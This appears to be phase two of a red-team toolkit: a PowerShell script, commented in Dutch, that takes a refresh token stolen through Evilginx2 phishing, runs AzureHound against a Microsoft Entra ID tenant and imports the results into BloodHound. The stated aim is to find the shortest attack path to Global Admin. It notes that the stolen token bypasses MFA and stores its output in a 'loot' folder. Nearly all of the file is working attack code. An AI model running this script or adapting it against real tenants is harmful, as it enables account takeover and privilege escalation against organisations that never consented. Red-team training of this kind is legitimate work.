# ============================================================
# Fase 2 — AzureHound + BloodHound: Entra ID aanvalspadmapping
# MITRE: T1526 (Cloud Service Discovery)
# TACTIC: Discovery
# ============================================================
# Wat dit script doet:
#   1. Inloggen met gestolen sessie-cookie (uit Evilginx2)
#   2. AzureHound uitvoeren om Entra ID-objecten te verzamelen
#   3. Data inladen in BloodHound voor aanvalspadvisualisatie
#
# Vereisten:
#   - AzureHound: https://github.com/BloodHoundAD/AzureHound
#   - BloodHound: https://github.com/BloodHoundAD/BloodHound
#   - Gestolen refresh-token of sessie-cookie uit fase 1

param(
    [string]$TenantId     = "",
    [string]$RefreshToken = "",   # Uit Evilginx2 loot: 'sessions' commando
    [string]$OutputDir    = ".\red-team\loot\azurehound"
)

Write-Host "==> Fase 2: AzureHound enumeratie" -ForegroundColor Cyan
Write-Host "    MITRE: T1526 — Cloud Service Discovery" -ForegroundColor Gray

# --- Stap 2a: AzureHound downloaden indien niet aanwezig ---
$AzureHoundPath = ".\tools\azurehound.exe"
if (-not (Test-Path $AzureHoundPath)) {
    Write-Host "==> AzureHound niet gevonden. Download van:"
    Write-Host "    https://github.com/BloodHoundAD/AzureHound/releases"
    Write-Host "    Plaats het in: .\tools\azurehound.exe"
    exit 1
}

New-Item -ItemType Directory -Force -Path $OutputDir | Out-Null

# --- Stap 2b: Enumeratie uitvoeren met gestolen refresh-token ---
# AzureHound gebruikt de refresh-token om tijdelijke access-tokens te halen
# voor Microsoft Graph en Azure Management API — geen MFA vereist
Write-Host "==> AzureHound uitvoeren tegen tenant: $TenantId ..."

$timestamp = Get-Date -Format "yyyyMMdd_HHmmss"
$outputFile = Join-Path $OutputDir "azurehound_$timestamp.json"

& $AzureHoundPath list all `
    --tenant   $TenantId `
    --refresh-token $RefreshToken `
    --output   $outputFile

Write-Host "    Resultaten opgeslagen: $outputFile" -ForegroundColor Green

# --- Stap 2c: Samenvatting van gevonden objecten ---
Write-Host ""
Write-Host "==> Gevonden objecten (samenvatting):"
$data = Get-Content $outputFile | ConvertFrom-Json
$data.data | Group-Object { $_.type } |
    Select-Object Name, Count |
    Format-Table -AutoSize

# --- Stap 2d: Importinstructie voor BloodHound ---
Write-Host ""
Write-Host "==> BloodHound-import:" -ForegroundColor Yellow
Write-Host "    1. Start BloodHound (neo4j vereist)"
Write-Host "    2. Klik op 'Upload Data' en selecteer: $outputFile"
Write-Host "    3. Zoek aanvalspad: Pre-Built Queries > 'Shortest Path to Global Admin'"
Write-Host "    4. Kijk naar over-privileged Managed Identity in het pad"
